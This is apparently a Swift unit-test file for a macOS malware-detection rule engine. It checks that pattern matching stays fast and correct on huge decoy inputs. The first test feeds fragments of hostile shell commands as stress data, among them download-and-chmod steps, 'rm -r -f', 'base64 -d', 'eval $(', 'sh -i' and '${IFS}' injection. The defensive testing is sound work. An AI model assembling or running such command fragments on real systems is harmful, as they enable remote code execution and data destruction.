        for piece in ["curl a", "curl ", "rm -r ", "rm -r -f ", "base64 -d ", "| tr 'a ", "eval $(", "xattr -c -", "chmod +x /tmp/.", "character id (", "curl -o /tmp/a;", "sh -i", "curl -o /tmp/a chmod +x /tmp/a ", "=$(curl ", "[1,", "'", "\"\"", "\\", "\\x", "$", "${IFS}", "' + '", "curl x|", "| sudo ", "| A=b ", "x\n", "x|\n", "x\\\n", "¬\n", " \n ", "QUJD", "QUJDQUJDQUJDQUJDQUJDQUJDQUJDQUJDQUJDQUJDQUJD\n"] {
            let text = Data(String(repeating: piece, count: 200_000 / piece.utf8.count).utf8), start = Date()
            _ = VirusRules.tricks.matches(in: Script.commands(in: text))
            XCTAssertLessThan(Date().timeIntervalSince(start), limit, piece)
        }
    }

    /// A very long, odd line makes the search of macOS give up without a word. The rest of the file still counts.
    func testLongDecoysHideNothing() {
        let book = RuleBook("rule A { strings: $a = /go((x)(-))+(y-)*evil[0-9]/ condition: $a } rule B { strings: $a = /(\\$\\{[A-Z]\\}){5,}/ condition: $a } rule C { strings: $a = /go((x)(-))+z|b{3}$/ condition: $a } rule D { strings: $a = /go((x)(-))+z|q-{1,9}evil/ condition: #a == 3 }")
        XCTAssertEqual(book.skipped, [])
        func found(_ text: String) -> [String] { book.matches(in: Data(text.utf8)) }
        let long = "go" + String(repeating: "x-", count: 300_000)
        XCTAssertNil(try? NSRegularExpression(pattern: "go((x)(-))+z").firstMatch(in: long + "\ngox-z", range: NSRange(location: 0, length: long.count + 6)), "macOS itself finds nothing")
        XCTAssertEqual(found(long), [])
        XCTAssertEqual(found(long + "\ngox-y-evil1 bbb"), ["A", "C"])
        XCTAssertEqual(found("gox-evil1 bbb " + long), ["A"], "only the end of the file is the end")
        XCTAssertEqual(found(String(repeating: "${A}", count: 200_000)), ["B"])
        XCTAssertEqual(found("q-evil \(long) q-evil \(String(repeating: "q-", count: 200_000)) q---evil"), ["D"], "each place counts once")
    }

    /// If a pattern takes too long, that is said, and the sweep goes on.
    func testSlowPatternsAreGivenUp() {
        let book = RuleBook("rule Slow { strings: $a = /(x-)+evil/ condition: $a } rule Good { strings: $a = \"word\" condition: $a }"), start = Date()
        XCTAssertEqual(book.matches(in: Data((String(repeating: "x-", count: 60_000) + " word").utf8), patience: 0.5), ["Good", RuleBook.tooSlow])
        XCTAssertLessThan(Date().timeIntervalSince(start), 4)
        XCTAssertEqual(book.matches(in: Data("x-evil word".utf8), patience: 0.5), ["Slow", "Good"])
    }
}
